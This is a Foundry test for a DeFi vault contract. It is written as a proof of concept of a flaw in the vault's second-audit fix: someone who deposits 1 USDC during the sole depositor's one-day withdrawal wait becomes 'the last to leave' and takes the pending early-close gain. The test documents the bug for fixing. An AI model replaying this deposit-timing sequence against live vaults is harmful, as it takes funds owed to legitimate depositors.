// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test, console2} from "forge-std/Test.sol";
import {RateOracle} from "src/RateOracle.sol";
import {ParityBook, IRenderer, IERC20, IERC20Metadata} from "src/ParityBook.sol";
import {ParityVault} from "src/ParityVault.sol";
import {PositionRenderer} from "src/PositionRenderer.sol";
import {TestPool, TestStable} from "src/testnet/TestPool.sol";

/// The only depositor leaves while a gain from an early close is still being shared out. The fix of the second audit
/// gives that gain to "the last to leave". Somebody who puts in 1 USDC during the depositor's one-day wait becomes the
/// last to leave instead, and walks away with the whole gain.
contract LastLeaverTest is Test {
    TestPool lender;
    TestStable usd;
    RateOracle oracle;
    ParityBook book;
    ParityVault vault;
    address lp = makeAddr("lp");
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        vm.warp(1_798_600_000);
        lender = new TestPool();
        usd = new TestStable("Test USD", "tUSD", address(lender));
        // flat rates, as on Morpho's USDC market: 4% supply, 6.3% borrow
        address a = lender.list(address(usd), 0.04e18, 0.063e18, 0, 0);
        oracle = new RateOracle(lender, 24 hours, 7);
        oracle.poke(address(usd));
        // the mainnet settings of script/DeployMainnet.s.sol
        ParityBook.Params memory p = ParityBook.Params({
            width: 0.1e18,
            feeRate: 0.002e18,
            feeShare: 0.5e18,
            vol: 0.08e18,
            ceiling: 0.2e18,
            maxUtil: 0.4e18,
            maxEarn: 0.045e18,
            minBorrow: 0.06e18,
            maxLock: 500_000e6,
            maxDeposit: 250_000e6,
            maxCap: 500_000e6
        });
        book = new ParityBook(
            IERC20Metadata(address(usd)),
            IERC20(a),
            oracle,
            250_000e6,
            makeAddr("gov"),
            makeAddr("guard"),
            makeAddr("sink"),
            IRenderer(address(new PositionRenderer())),
            p
        );
        vault = book.vault();
        _fund(lp, 100_000e6);
        _fund(alice, 200_000e6);
        _fund(bob, 1e6);
    }

    function _fund(address who, uint256 amount) internal {
        usd.mint(who, amount);
        vm.startPrank(who);
        usd.approve(address(book), type(uint256).max);
        usd.approve(address(vault), type(uint256).max);
        vm.stopPrank();
    }

    function _days(uint256 n) internal {
        for (uint256 i; i < n; ++i) {
            skip(1 days);
            book.roll();
        }
    }

    function test_dustDepositTakesTheLastLeaversGain() public {
        vm.prank(lp);
        vault.deposit(100_000e6, lp, 0);
        _days(9); // oracle history, and the deposit settles

        // A fixed deposit is opened and closed early: the vault keeps a penalty, shared out over seven days.
        vm.startPrank(alice);
        (uint256 id,) = book.open(ParityBook.Kind.EARN, 180 days, 200_000e6, 0, 0, type(uint256).max, 0, alice);
        book.close(id, 0);
        vm.stopPrank();
        uint256 gain = vault.pendingGain();
        console2.log("pending gain          ", gain);
        assertGt(gain, 100e6);

        // The only depositor asks to leave. The request is public and takes a day.
        uint256 lpShares = vault.balanceOf(lp);
        vm.prank(lp);
        vault.requestWithdraw(lpShares);

        // What the depositor gets when nobody interferes: the last to leave takes the pending gain.
        uint256 snap = vm.snapshotState();
        skip(1 days);
        vm.prank(lp);
        uint256 alone = vault.claimWithdraw(lpShares, 0);
        console2.log("lp alone gets         ", alone);
        vm.revertToState(snap);

        // Bob puts in one USDC during the wait.
        vm.prank(bob);
        vault.deposit(1e6, bob, 0);
        skip(1 days);
        vm.prank(lp);
        uint256 lpOut = vault.claimWithdraw(lpShares, 0);
        console2.log("lp gets with bob there", lpOut);
        console2.log("lp is short           ", alone - lpOut);

        uint256 bobShares = vault.balanceOf(bob);
        vm.startPrank(bob);
        vault.requestWithdraw(bobShares);
        skip(1 days);
        uint256 bobOut = vault.claimWithdraw(bobShares, 0);
        vm.stopPrank();
        console2.log("bob put in            ", uint256(1e6));
        console2.log("bob takes out         ", bobOut);

        // Two days in the vault with one USDC, arriving after the gain was made, must not pay hundreds of USDC.
        assertLe(bobOut, 1e6 + gain / 100, "a one USDC deposit took the gain the last depositor was leaving with");
    }
}
